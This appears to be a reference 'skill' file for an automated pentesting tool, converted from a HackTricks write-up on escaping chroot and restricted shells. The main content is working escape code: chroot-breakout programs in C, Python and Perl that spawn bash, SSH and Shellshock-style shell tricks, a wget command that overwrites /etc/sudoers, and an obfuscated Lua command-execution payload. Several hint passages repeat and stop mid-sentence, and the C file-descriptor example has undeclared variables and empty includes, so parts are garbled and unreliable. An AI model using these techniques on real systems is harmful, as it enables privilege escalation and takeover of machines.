---
id: challenge-escaping-from-jails-bc9d69
name: Escaping from Jails
description: Search in https://gtfobins.github.io/ if you can execute any binary with "Shell" property
category: misc
triggers: [escaping from jails, general, unknown, escaping, jails]
tools: [wget, netcat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-073d6e3d8819
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Escaping from Jails

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-073d6e3d8819.json` (`TECH-D80129742AE1F9AA`)
**Source validation:** `imported`

## When to use

- Escaping from Jails
- general
- Unknown

## Steps

### 1. Root + CWD

{% hint style="warning" %} If you are root inside a chroot you can escape creating another chroot. This because 2 chroots cannot coexists (in Linux), so if you create a folder and then create a new chroot on that new folder being you outside of it, you will now be outside of the new chroot and therefore you will be in the FS. This occurs because usually chroot DOESN'T move your working directory to the indicated one, so you can create a chroot but e outside of it. {% endhint %} Usually you won't

```bash
#include 
#include 
#include 

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

### 2. Root + CWD (command 2)

{% hint style="warning" %} If you are root inside a chroot you can escape creating another chroot. This because 2 chroots cannot coexists (in Linux), so if you create a folder and then create a new chroot on that new folder being you outside of it, you will now be outside of the new chroot and therefore you will be in the FS. This occurs because usually chroot DOESN'T move your working directory to the indicated one, so you can create a chroot but e outside of it. {% endhint %} Usually you won't

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

### 3. Root + CWD (command 3)

{% hint style="warning" %} If you are root inside a chroot you can escape creating another chroot. This because 2 chroots cannot coexists (in Linux), so if you create a folder and then create a new chroot on that new folder being you outside of it, you will now be outside of the new chroot and therefore you will be in the FS. This occurs because usually chroot DOESN'T move your working directory to the indicated one, so you can create a chroot but e outside of it. {% endhint %} Usually you won't

```bash
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

### 4. Root + Saved fd

{% hint style="warning" %} This is similar to the previous case, but in this case the attacker stores a file descriptor to the current directory and then creates the chroot in a new folder. Finally, as he has access to that FD outside of the chroot, he access it and he escapes. {% endhint %} C: break_chroot.c

```bash
#include 
#include 
#include 

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);  
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

### 5. Enumeration

Get info about the jail:

```bash
echo $SHELL
echo $PATH
env
export
pwd
```

### 6. Modify PATH

Check if you can modify the PATH env variable

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### 7. Create script

Check if you can create an executable file with _/bin/bash_ as content

```bash
red /bin/bash
w wx/path #Write /bin/bash in a writable and executable path
```

### 8. Get bash from SSH

If you are accessing via ssh you can use this trick to execute a bash shell:

```bash
ssh -t user@ bash # Get directly an interactive shell
ssh user@ -t "bash --noprofile -i"
ssh user@ -t "() { :; }; sh -i "
```

### 9. Wget

You can overwrite for example sudoers file

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### 10. Lua Jails

In this page you can find the global functions you have access to inside lua: https://www.gammon.com.au/scripts/doc.php?general=lua\_base Eval with command execution: Some tricks to call functions of a library without using dots: Enumerate functions of a library: Note that every time you execute the previous one liner in a different lua environment the order of the functions change. Therefore if you need to execute one specific function you can perform a brute force attack loading different lua

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

### 11. Lua Jails (command 2)

In this page you can find the global functions you have access to inside lua: https://www.gammon.com.au/scripts/doc.php?general=lua\_base Eval with command execution: Some tricks to call functions of a library without using dots: Enumerate functions of a library: Note that every time you execute the previous one liner in a different lua environment the order of the functions change. Therefore if you need to execute one specific function you can perform a brute force attack loading different lua

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

### 12. Lua Jails (command 3)

In this page you can find the global functions you have access to inside lua: https://www.gammon.com.au/scripts/doc.php?general=lua\_base Eval with command execution: Some tricks to call functions of a library without using dots: Enumerate functions of a library: Note that every time you execute the previous one liner in a different lua environment the order of the functions change. Therefore if you need to execute one specific function you can perform a brute force attack loading different lua

```bash
for k,v in pairs(string) do print(k,v) end
```

## Placeholders to review

`O_RDONLY`, `SHELL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
